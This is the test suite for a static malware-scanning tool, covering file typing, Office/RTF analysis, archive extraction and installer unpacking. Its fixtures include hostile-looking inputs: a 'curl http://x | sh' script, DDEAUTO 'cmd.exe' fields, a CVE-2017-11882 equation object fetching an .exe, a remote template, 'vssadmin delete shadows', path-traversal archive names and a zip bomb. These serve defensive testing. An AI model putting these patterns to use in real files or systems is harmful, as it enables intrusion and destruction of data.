"""File types, archives, installers and big files (static scan)."""

import base64
import os
import random
import shutil
import sys
import types
import zipfile
from pathlib import Path

import pytest

from builders import make_cfb, make_docx, make_ole_package, make_rtf
from localrun.run import office as run_office
from localrun.run import plan
from localrun.static_scan import container, office, scanner, scripts, tools_run
from localrun.static_scan.analysis import OK, StepResult, analyze
from localrun.static_scan.filetype import (SCAN_ONLY_KINDS, SUPPORTED_EXTENSIONS, check_extension, detect_bytes)
from localrun.static_scan.intake import IntakeError, inspect, prepare_sample
from localrun.util import proc

SEVEN_ZIP = shutil.which("7z") or shutil.which("7z.exe") or next(
    (p for p in (r"C:\Program Files\7-Zip\7z.exe",) if os.path.isfile(p)), None)
needs_7z = pytest.mark.skipif(not SEVEN_ZIP, reason="7-Zip not installed")

# Made with Windows' own encoder (Scripting.Encoder).
VBE = base64.b64decode("I0B+XlZBQUFBQT09dixtQzbpUEQrL0RAI0AmOWtzUENAI0AmbH54LEpDf3NWS1BAIXFHLlY5QCosQCR+RlRUdUpAI0AmcWptTWsyT2MybTRHLGx+WywtKFouZDBAI0AmMVJNQUFBPT1eI35AAA==")
JSE = base64.b64decode("I0B+Xkp3QUFBQT09LW1EflhQe1BGcEAmcWptTWsyWWMyXjRLYEJOZCssQlAzfmEjcEAmZGdvQUFBPT1eI35AAA==")


class Cfg:
    def __init__(self, **static_scan):
        self.raw = {"static_scan": static_scan}

    def get(self, *keys, default=None):
        node = self.raw
        for k in keys:
            if not isinstance(node, dict) or k not in node:
                return default
            node = node[k]
        return node


# ---------------------------------------------------------------- file types
@pytest.mark.parametrize("name,data,kind", [
    ("a.hta", b"<html><script language='VBScript'>x</script></html>", "hta"),
    ("a.wsf", b"<job><script language='JScript'>x</script></job>", "wsf"),
    ("a.vbe", VBE, "vbe"),
    ("a.jse", JSE, "jse"),
    ("a.sh", b"#!/bin/bash\ncurl http://x | sh\n", "sh"),
    ("a", b"#!/usr/bin/env bash\nid\n", "sh"),
    ("a.rtf", make_rtf(), "rtf"),
    ("a.rtf", b"\r\n{\\rt1 malformed header that Word still opens}", "rtf"),
])
def test_new_types_accepted(name, data, kind):
    tc = check_extension(name, detect_bytes(data))
    assert tc.accepted and not tc.needs_script_choice and tc.effective_type == kind


def test_rtf_named_doc_is_treated_as_rtf():
    tc = check_extension("invoice.doc", detect_bytes(make_rtf()))
    assert tc.effective_type == "rtf" and "does not match" in tc.warnings[0]


def test_python_script_still_asks():
    tc = check_extension("a.txt", detect_bytes(b"#!/usr/bin/env python\nprint(1)\n"))
    assert tc.needs_script_choice


def test_containers_are_opened_not_analyzed(tmp_path):
    for name in ("a.zip", "photo.jpg"):
        with zipfile.ZipFile(tmp_path / name, "w") as z:
            z.writestr("x.bat", "echo")
        tc = inspect(tmp_path / name, 10)
        assert tc.accepted and tc.is_container
        with pytest.raises(IntakeError, match="inside the archive"):
            prepare_sample(tmp_path / name, tmp_path / "w", tc)
    iso = bytearray(0x8800)
    iso[0x8001:0x8006] = b"CD001"
    assert check_extension("a.iso", detect_bytes(bytes(iso))).is_container
    assert check_extension("a.7z", detect_bytes(b"7z\xbc\xaf\x27\x1c" + bytes(40))).is_container


def test_every_kind_can_run_or_is_scan_only(tmp_path):
    """No supported type may reach Run now without a way to start it."""
    from localrun.gui.main_window import DOC_APP_FOR_TYPE
    from localrun.static_scan.filetype import CONTAINER_KINDS
    apps = {k: f"C:\\Apps\\{a}.exe" for k, a in DOC_APP_FOR_TYPE.items()}
    for kind in set(SUPPORTED_EXTENSIONS) - set(CONTAINER_KINDS) - {"dll", "lnk", "msix"}:
        build = lambda: plan.build_plan(kind, f"C:\\w\\s.{kind}", system_root="C:\\Windows", doc_apps=apps,
                                        run_dir="C:\\w\\run")
        if kind in SCAN_ONLY_KINDS:
            with pytest.raises(plan.PlanError, match="only scans"):
                build()
        else:
            assert f"s.{kind}" in build().command_line


def test_office_kinds_have_an_app_in_the_config(cfg):
    from localrun.gui.main_window import DOC_APP_FOR_TYPE
    in_config = {t: a["id"] for a in cfg.get("documents", "apps") for t in a["file_types"]}
    assert in_config == DOC_APP_FOR_TYPE


@pytest.mark.parametrize("kind,app", [("doc", "Word"), ("rtf", "Word"), ("docm", "Word"), ("xls", "Excel"), ("xlsb", "Excel"),
                                      ("ppt", "PowerPoint"), ("pptm", "PowerPoint")])
def test_macro_setting_goes_to_the_right_app(cfg, fake_registry, tmp_path, kind, app):
    path = tmp_path / "b.json"
    cfg.raw["documents"]["macro_backup_file"] = str(path)
    run_office.enable_macros(cfg, fake_registry, kind)
    changed = [key for (_h, key, _n) in fake_registry.values]
    assert changed == [f"software\\microsoft\\office\\16.0\\{app.lower()}\\security"]


# ---------------------------------------------------------------- encoded scripts
def test_encoded_scripts_are_decoded():
    vbs = scripts.find_encoded(scripts.decode_bytes(VBE))[0]
    assert vbs.decoded == ("' caf\xe9 test\r\nDim a\r\na = \"Hello <World> @ 100%\"\r\nWScript.Echo a & vbCrLf\r\n")
    assert scripts.find_encoded(scripts.decode_bytes(JSE))[0].decoded == "var x = 1;\nWScript.Echo('jse ' + x);\n"


def test_encoded_script_inside_hta_is_found():
    page = b'<html><script language="VBScript.Encode">' + VBE + b"</script></html>"
    assert "WScript.Echo" in scripts.find_encoded(scripts.decode_bytes(page))[0].decoded


# ---------------------------------------------------------------- office
def features(kind, info, load):
    return analyze(kind, {"office": StepResult("office", "Office", OK, data=info)}, *load)


@pytest.fixture(scope="module")
def load():
    scoring = scanner.ScoringConfig.load()
    return scoring, scanner.StaticRules.load(scoring=scoring), scanner.EvasionConfig.load()


def ids(analysis):
    return {d.rule_id for d in analysis.detections}


def test_rtf_equation_exploit_object(tmp_path, load):
    p = tmp_path / "a.rtf"
    p.write_bytes(make_rtf([("eQuatIon.3", b"\x01\x02http://203.0.113.9/x.exe\x00" + bytes(50))]))
    info = office.analyze_office(p, "rtf")
    assert "CVE-2017-11882" in info.exploit_objects[0]
    a = features("rtf", info, load)
    assert "STATIC_OFFICE_EXPLOIT_OBJECT" in ids(a)
    assert any("203.0.113.9" in u for u in a.iocs.urls)


def test_rtf_embedded_program_and_template(tmp_path, load):
    p = tmp_path / "a.rtf"
    p.write_bytes(make_rtf([("Package", make_ole_package("invoice.js", b"new ActiveXObject('WScript.Shell')", False))],
                           "{\\*\\template \\'68ttp://203.0.113.9/t.dotm}"))
    info = office.analyze_office(p, "rtf")
    assert [(x.name, x.program) for x in info.embedded] == [("invoice.js", True)]
    assert info.external_relationships[0]["target"] == "http://203.0.113.9/t.dotm"
    assert {"STATIC_OFFICE_EMBEDDED_PROGRAM", "STATIC_OFFICE_REMOTE_TEMPLATE"} <= ids(features("rtf", info, load))


def test_plain_rtf_is_clean(tmp_path, load):
    p = tmp_path / "a.rtf"
    p.write_bytes(make_rtf(extra="{\\*\\template C:\\\\Users\\\\me\\\\Normal.dotm}{\\field{\\*\\fldinst PAGE }}"))
    info = office.analyze_office(p, "rtf")
    assert not (info.embedded or info.exploit_objects or info.dde or info.external_relationships or info.notes)
    assert not ids(features("rtf", info, load))


def test_rtf_dde(tmp_path):
    p = tmp_path / "a.rtf"
    p.write_bytes(make_rtf(extra="{\\field{\\*\\fldinst DDEAUTO cmd.exe \"/c calc\"}}"))
    assert "cmd.exe" in office.analyze_office(p, "rtf").dde[0]


@pytest.mark.parametrize("wide", [False, True])
def test_old_word_dde_and_embedded_file(tmp_path, load, wide):
    text = "Hello \x13 DDEAUTO cmd.exe \"/c calc\" \x14x\x15"
    p = make_cfb(tmp_path / "a.doc", {
        "WordDocument": bytes(513 if wide else 512) + text.encode("utf-16-le" if wide else "latin-1"),
        "ObjectPool/\x01Ole10Native": make_ole_package("run me.exe", b"MZ" + bytes(100))},
        clsid="00020906-0000-0000-C000-000000000046")
    assert inspect(p, 10).effective_type == "doc"
    info = office.analyze_office(p, "doc")
    assert len(info.dde) == 1 and "cmd.exe" in info.dde[0]
    assert [(x.name, x.size, x.program) for x in info.embedded] == [("run me.exe", 102, True)]
    assert not info.notes
    assert {"STATIC_OFFICE_DDE", "STATIC_OFFICE_EMBEDDED_PROGRAM"} <= ids(features("doc", info, load))


def test_docx_embedded_package(tmp_path, load):
    p = make_docx(tmp_path / "a.docx")
    ole = make_cfb(tmp_path / "o.bin", {"\x01Ole10Native": make_ole_package("notes.txt", b"hello")})
    with zipfile.ZipFile(p, "a") as z:
        z.write(ole, "word/embeddings/oleObject1.bin")
        z.writestr("word/embeddings/Microsoft_Excel_Sheet1.xlsx", b"PK\x03\x04")       # a normal chart
    info = office.analyze_office(p, "docx")
    assert [(x.name, x.program) for x in info.embedded] == [("notes.txt", False)]
    found = ids(features("docx", info, load))
    assert "STATIC_OFFICE_EMBEDDED_FILE" in found and "STATIC_OFFICE_EMBEDDED_PROGRAM" not in found


def test_pptx_slide_that_starts_a_program(tmp_path, load):
    p = tmp_path / "a.pptx"
    with zipfile.ZipFile(p, "w") as z:
        z.writestr("[Content_Types].xml", '<Types><Override PartName="/ppt/presentation.xml" ContentType="application/vnd.'
                   'openxmlformats-officedocument.presentationml.presentation.main+xml"/></Types>')
        z.writestr("ppt/presentation.xml", "<p:presentation/>")
        z.writestr("ppt/slides/slide1.xml", '<a:hlinkMouseOver r:id="rId2" action="ppaction://program"/>'
                                            '<a:hlinkClick r:id="rId3" action="ppaction://hlinksldjump"/>')
        z.writestr("ppt/slides/_rels/slide1.xml.rels", '<Relationships><Relationship Id="rId2" Type="http://x/hyperlink" '
                   'Target="file:///C:\\Windows\\System32\\cmd.exe" TargetMode="External"/></Relationships>')
    info = office.analyze_office(p, "pptx")
    assert len(info.run_actions) == 1 and "mouse movement" in info.run_actions[0] and "cmd.exe" in info.run_actions[0]
    assert "STATIC_OFFICE_RUN_ACTION" in ids(features("pptx", info, load))


# ---------------------------------------------------------------- archives: pick one file
@pytest.fixture
def files(tmp_path):
    d = tmp_path / "src"
    d.mkdir()
    (d / "in ner.bat").write_bytes(b"echo hi\r\n")
    (d / "t\xe9st \u044b.exe").write_bytes(b"MZfake")
    (d / "read.me").write_bytes(b"x" * 5000)
    return d


def pack(out: Path, src: Path, *options) -> Path:
    res = proc.run([SEVEN_ZIP, "a", "-y", *options, str(out), str(src / "*")], timeout=60)
    assert res.ok, res.output
    return out


@needs_7z
class TestContainers:
    @pytest.mark.parametrize("name,options", [
        ("a.zip", []), ("a.7z", []), ("e.zip", ["-pinfected"]), ("e.zip", ["-pinfected", "-mem=AES256"]),
        ("e.7z", ["-pinfected"]), ("h.7z", ["-pinfected", "-mhe=on"])])
    def test_every_file_can_be_taken_out(self, tmp_path, files, name, options):
        arc = pack(tmp_path / name, files, *options)
        listing = container.list_files(SEVEN_ZIP, arc, ["infected"], 60)
        assert [e["path"] for e in listing.entries][-1] == "read.me"       # unknown types last
        for e in listing.entries:
            out = container.extract_file(SEVEN_ZIP, listing, e, ["wrong", "infected"], tmp_path / "out", 10, 60)
            assert out.parent == tmp_path / "out" and out.read_bytes() == (files / e["path"]).read_bytes()

    @pytest.mark.parametrize("options", [["-mhe=on"], []])
    def test_wrong_password_asks(self, tmp_path, files, options):
        arc = pack(tmp_path / "a.7z", files, "-psecret", *options)
        with pytest.raises(container.WrongPassword):
            listing = container.list_files(SEVEN_ZIP, arc, ["infected"], 60)
            container.extract_file(SEVEN_ZIP, listing, listing.entries[0], ["infected"], tmp_path / "out", 10, 60)
        assert not list((tmp_path / "out").glob("*")) if (tmp_path / "out").exists() else True

    def test_names_cannot_leave_the_folder(self, tmp_path):
        with zipfile.ZipFile(tmp_path / "a.zip", "w") as z:
            for n in ("../../up.exe", "C:/abs.exe", "-dash.bat", "@list.bat", "we[i]rd.js"):
                z.writestr(n, "x")
        listing = container.list_files(SEVEN_ZIP, tmp_path / "a.zip", [], 60)
        assert len(listing.entries) == 5
        for e in listing.entries:
            assert container.extract_file(SEVEN_ZIP, listing, e, [], tmp_path / "out", 10, 60).parent == tmp_path / "out"

    def test_size_limit_holds_when_the_archive_lies(self, tmp_path):
        with zipfile.ZipFile(tmp_path / "a.zip", "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr("bomb.exe", bytes(5 * 1024 * 1024))
        listing = container.list_files(SEVEN_ZIP, tmp_path / "a.zip", [], 60)
        with pytest.raises(container.ContainerError, match="larger than 2 MB"):
            container.extract_file(SEVEN_ZIP, listing, listing.entries[0], [], tmp_path / "out", 2, 60)
        listing.entries[0]["size"] = 5
        with pytest.raises(container.ContainerError, match="more than 2 MB"):
            container.extract_file(SEVEN_ZIP, listing, listing.entries[0], [], tmp_path / "out", 2, 60)
        assert not (tmp_path / "out" / "bomb.exe").exists()

    def test_same_name_twice_is_refused(self, tmp_path):
        with zipfile.ZipFile(tmp_path / "a.zip", "w") as z, pytest.warns(UserWarning):
            z.writestr("a.exe", "1")
            z.writestr("a.exe", "2")
        listing = container.list_files(SEVEN_ZIP, tmp_path / "a.zip", [], 60)
        with pytest.raises(container.ContainerError, match="more than one file"):
            container.extract_file(SEVEN_ZIP, listing, listing.entries[0], [], tmp_path / "out", 10, 60)

    def test_picked_file_remembers_where_it_came_from(self, tmp_path):
        p = tmp_path / "a.bat"
        p.write_bytes(b"echo\r\n")
        s = prepare_sample(p, tmp_path / "w", inspect(p, 10), container="C:\\mail.zip > in\\a.bat")
        assert s.shown_path == "C:\\mail.zip > in\\a.bat" and s.working_path.read_bytes() == b"echo\r\n"


def test_run_to_file_timeout(tmp_path):
    res, too_big = proc.run_to_file([sys.executable, "-c", "import time; time.sleep(30)"], tmp_path / "o", 10, 1)
    assert res.timed_out and not too_big


# ---------------------------------------------------------------- installers and big packages
@pytest.fixture
def scan(tmp_path, monkeypatch):
    """Run the package step without YARA (it has its own tests)."""
    monkeypatch.setattr(scanner, "forge_rules", lambda cfg: None)
    monkeypatch.setattr(scanner, "evasion_rules", lambda cfg: None)
    scanned = []
    monkeypatch.setattr(scanner, "yara_scan", lambda rules, path, timeout, label, kind="": scanned.append(label) or [])

    def run(sample, kind="exe", **limits):
        scanned.clear()
        ctx = scanner.ScanContext(Path(sample), kind, tmp_path / "scan", {"7zip": SEVEN_ZIP}, Cfg(**limits), Path(sample).name)
        ctx.out_dir.mkdir(exist_ok=True)
        out = scanner.step_archive(ctx, 60)
        out["scanned"] = list(dict.fromkeys(s.removeprefix("extracted ") for s in scanned))
        return out
    return run


def names(result):
    return [e["path"] for e in result["extracted"]]


@needs_7z
class TestInstallers:
    @pytest.fixture
    def sfx(self, tmp_path, files):
        module = Path(SEVEN_ZIP).with_name("7z.sfx")
        if not module.is_file():
            pytest.skip("7z.sfx is not installed")
        return pack(tmp_path / "setup.exe", files, f"-sfx{module}")

    def test_sfx_is_unpacked_and_scanned(self, sfx, scan):
        r = scan(sfx)
        assert r["format"] == "7z" and not r["problems"]
        assert set(names(r)) == {"package/in ner.bat", "package/t\xe9st \u044b.exe", "package/read.me"}
        assert any("echo hi" in text for text, _ in r["texts"]) and r["scanned"][-1] == "package/read.me"

    def test_normal_program_is_left_alone(self, scan, tmp_path):
        r = scan(Path(SEVEN_ZIP))
        assert r["format"] == "" and not (r["extracted"] or r["problems"] or r["entries"])
        assert not (tmp_path / "scan" / "extracted").exists()

    def test_broken_program_does_not_fail_the_step(self, scan, tmp_path):
        p = tmp_path / "x.exe"
        p.write_bytes(b"MZ" + bytes(100))
        assert scan(p)["format"] == ""

    def test_payload_archive_inside_an_installer(self, tmp_path, files, scan):
        """Electron style: the installer holds app-64.7z, which holds the program."""
        inner = tmp_path / "inner"
        inner.mkdir()
        pack(inner / "app-64.7z", files)
        module = Path(SEVEN_ZIP).with_name("7z.sfx")
        if not module.is_file():
            pytest.skip("7z.sfx is not installed")
        r = scan(pack(tmp_path / "setup.exe", inner, f"-sfx{module}"))
        assert "inner/app-64.7z/in ner.bat" in names(r)

    def test_protected_installer_is_reported(self, tmp_path, files, scan):
        module = Path(SEVEN_ZIP).with_name("7z.sfx")
        if not module.is_file():
            pytest.skip("7z.sfx is not installed")
        r = scan(pack(tmp_path / "setup.exe", files, "-psecret", f"-sfx{module}"))
        assert "password-protected" in r["problems"][0]

    def test_nsis_that_7zip_cannot_read_is_reported(self, tmp_path, scan):
        p = tmp_path / "x.exe"
        p.write_bytes(b"MZ" + bytes(100) + b"\xef\xbe\xad\xdeNullsoftInst" + bytes(100))
        r = scan(p)
        assert r["format"] == "nsis" and "were not checked" in r["problems"][0]

    def test_inno_setup_without_the_extra_tool(self, tmp_path, scan):
        p = tmp_path / "x.exe"
        p.write_bytes(b"MZ" + bytes(100) + b"Inno Setup Setup Data (6.2.0)" + bytes(100))
        r = scan(p)
        assert r["format"] == "inno setup" and "were not unpacked" in r["problems"][0]

    def test_inno_setup_with_the_extra_tool(self, tmp_path, scan, monkeypatch):
        p = tmp_path / "x.exe"
        p.write_bytes(b"MZ" + bytes(100) + b"Inno Setup Setup Data (6.2.0)" + bytes(100))
        monkeypatch.setattr(Cfg, "tool_spec", lambda self, t: {"exe": ["x"]}, raising=False)
        monkeypatch.setattr(scanner, "find_tool", lambda cfg, t: (f"C:\\{t}.exe" if t == "innounp" else None, "", ""))
        real, calls = proc.run, []

        def run(args, timeout, **kw):
            if "innounp" not in args[0]:
                return real(args, timeout=timeout, **kw)
            calls.append(args)
            dest = Path(next(a for a in args if a.startswith("-d"))[2:])
            (dest / "{app}").mkdir()
            (dest / "{app}" / "tool.ps1").write_text("vssadmin delete shadows")
            return proc.ProcResult(args, 0)
        monkeypatch.setattr(scanner.proc, "run", run)
        r = scan(p)
        assert calls and names(r) == ["package/{app}/tool.ps1"] and not r["problems"]


@needs_7z
class TestBigPackages:
    def test_too_many_files_programs_first(self, tmp_path, scan):
        p = tmp_path / "a.msix"
        with zipfile.ZipFile(p, "w") as z:
            for i in range(30):
                z.writestr(f"img/{i:02}.png", b"x")
            z.writestr("we[i]rd dir/zz evil.exe", b"MZ")
            z.writestr("odd", b"y")
        r = scan(p, "msix", archive_max_files=5)
        assert len(names(r)) == 5 and {"package/we[i]rd dir/zz evil.exe", "package/odd"} <= set(names(r))
        assert "27 of 32 files were not unpacked" in r["problems"][0] and "img/" in r["problems"][0].replace("\\", "/")

    def test_too_big_programs_first(self, tmp_path, scan):
        p = tmp_path / "a.msix"
        with zipfile.ZipFile(p, "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr("a.mp4", bytes(1024 * 1024))
            z.writestr("b.exe", b"MZ" + bytes(900 * 1024))
        r = scan(p, "msix", archive_max_total_mb=1)
        assert names(r) == ["package/b.exe"] and "a.mp4" in r["problems"][0]

    def test_scan_limit_takes_programs_first(self, tmp_path, scan):
        p = tmp_path / "a.msix"
        with zipfile.ZipFile(p, "w") as z:
            for i in range(5):
                z.writestr(f"{i}.png", b"x")
            z.writestr("z.ps1", b"whoami")
        r = scan(p, "msix", archive_max_scanned_files=2)
        assert r["scanned"][0] == "package/z.ps1" and len(r["scanned"]) == 2
        assert "Only 2 of 6" in r["problems"][0]

    def test_time_limit_keeps_the_results(self, tmp_path, scan, monkeypatch):
        p = tmp_path / "a.msix"
        with zipfile.ZipFile(p, "w") as z:
            z.writestr("a.ps1", b"whoami")
            z.writestr("b.ps1", b"whoami")
        done = []

        def slow(rules, path, timeout, label, kind=""):
            done.append(label)
            if len(done) > 2:
                raise tools_run.ToolError("YARA timed out", timed_out=True)
            return []
        monkeypatch.setattr(scanner, "yara_scan", slow)
        r = scan(p, "msix")
        assert "Time limit reached: 1 of 2" in r["problems"][0] and len(r["texts"]) == 1


# ---------------------------------------------------------------- big files
def ctx_for(path, **limits):
    return scanner.ScanContext(path, "exe", path.parent, {}, Cfg(**limits), path.name)


def test_strings_from_the_end_of_a_big_file(tmp_path):
    mb = 1024 * 1024
    p = tmp_path / "a.exe"
    p.write_bytes(b"MZ start-string".ljust(3 * mb, b"\0") + b"middle-string".ljust(2 * mb, b"\0") + b"http://end.example/x")
    found = scanner.step_strings(ctx_for(p, strings_max_mb=2, strings_tail_mb=1), 60)
    texts = {s.text: s.offset for s in found}
    assert "MZ start-string" in texts and "middle-string" not in texts
    assert texts["http://end.example/x"] == 5 * mb and found.not_read == 5 * mb + 20 - 3 * mb
    whole = scanner.step_strings(ctx_for(p, strings_max_mb=64), 60)
    assert len(whole) == 3 and whole.not_read == 0
    overlap = scanner.step_strings(ctx_for(p, strings_max_mb=4, strings_tail_mb=16), 60)
    assert len(overlap) == 3 and overlap.not_read == 0


@pytest.mark.parametrize("filler,padded", [("zero", True), ("repeat", True), ("random", False)])
def test_padded_file(tmp_path, load, filler, padded):
    mb = 1024 * 1024
    block = random.Random(1).randbytes(65536)
    data = {"zero": lambda: bytes(30 * mb), "repeat": lambda: block * 480,
            "random": lambda: random.Random(2).randbytes(30 * mb)}[filler]()
    p = tmp_path / "a.exe"
    p.write_bytes(b"MZ" + random.Random(3).randbytes(65534) + data)
    hashes = scanner.step_hashes(ctx_for(p), 60)
    a = analyze("exe", {"hashes": StepResult("hashes", "Hashes", OK, data=hashes)}, *load)
    assert ("STATIC_PADDED" in ids(a)) is padded


def test_small_or_lightly_padded_files_are_not_flagged(load):
    mb = 1024 * 1024
    for size, padding in ((10 * mb, 9 * mb), (100 * mb, 30 * mb)):
        a = analyze("exe", {"hashes": StepResult("hashes", "Hashes", OK, data={"size": size, "padding": padding})}, *load)
        assert "STATIC_PADDED" not in ids(a)


# ---------------------------------------------------------------- window
@pytest.fixture
def window(cfg, monkeypatch):
    pytest.importorskip("PySide6.QtWidgets")
    from PySide6.QtWidgets import QApplication
    app = QApplication.instance() or QApplication([])
    from localrun.checks.models import CheckReport, CheckResult, Group, Status
    from localrun.gui import main_window
    monkeypatch.setattr(main_window.MainWindow, "run_checks", lambda self: None)
    w = main_window.MainWindow(cfg)
    w.report = CheckReport([CheckResult("7zip", "7-Zip", Group.STATIC, Status.READY, path=SEVEN_ZIP)])

    class Host:                                      # runs the work at once instead of in a thread
        def start(self, worker, on_done=None, on_fail=None, on_progress=None):
            on_done(worker.fn(*worker.args, **worker.kwargs))
    w.host = Host()
    w._app = app
    return w


def test_scan_only_blocks_run_now(window):
    window.scanner = types.SimpleNamespace(analysis=object(), failed=[])
    window.sample = types.SimpleNamespace(type_check=types.SimpleNamespace(effective_type="sh"))
    assert window.run_now_blockers() == [".sh files are only scanned: Windows does not run them by itself."]
    assert "Not available" in window._run_now_text("sh")


@needs_7z
def test_window_picks_a_file_in_a_nested_protected_zip(window, tmp_path, files, monkeypatch):
    from localrun.gui import main_window
    window.cfg.raw["work_dir"] = str(tmp_path / "LocalRun")
    inner = tmp_path / "inner"
    inner.mkdir()
    pack(inner / "mail.zip", files, "-psecret")
    outer = pack(tmp_path / "outer.zip", inner)
    asked, seen = [], []
    monkeypatch.setattr(main_window.QInputDialog, "getText", lambda *a, **k: asked.append(a[2]) or ("secret", True))

    class Pick:
        def __init__(self, listing, title, parent):
            seen.append(title)
            self.entry = listing.entries[0]

        def exec(self):
            return 1
    monkeypatch.setattr(main_window, "ContainerDialog", Pick)
    monkeypatch.setattr(window, "start_scan", lambda: None)
    window._clear_unpacked()
    window._inspect(str(outer))
    s = window.sample
    assert s.working_path.name == "in_ner.bat" and s.working_path.read_bytes() == b"echo hi\r\n"
    assert s.shown_path == f"{outer} > mail.zip > in ner.bat" and seen == [str(outer), f"{outer} > mail.zip"]
    assert len(asked) == 1 and not (tmp_path / "LocalRun" / "_unpacked").exists()


@needs_7z
def test_picker_shows_tricky_names(window, tmp_path):
    from localrun.gui.container_dialog import ContainerDialog
    listing = container.Listing(tmp_path / "a.zip", [
        {"path": "annexe\u202efdp.exe", "size": 5, "encrypted": False}, {"path": "b.xyz", "size": 1, "encrypted": True}])
    d = ContainerDialog(listing, "a.zip")
    assert d.tree.topLevelItem(0).text(0) == "annexe\u25a1fdp.exe"
    d.filter.setText("XYZ")
    d.accept()
    assert d.entry["path"] == "b.xyz"
    d.entry = None
    d.filter.setText("nothing")
    d.accept()
    assert d.entry is None
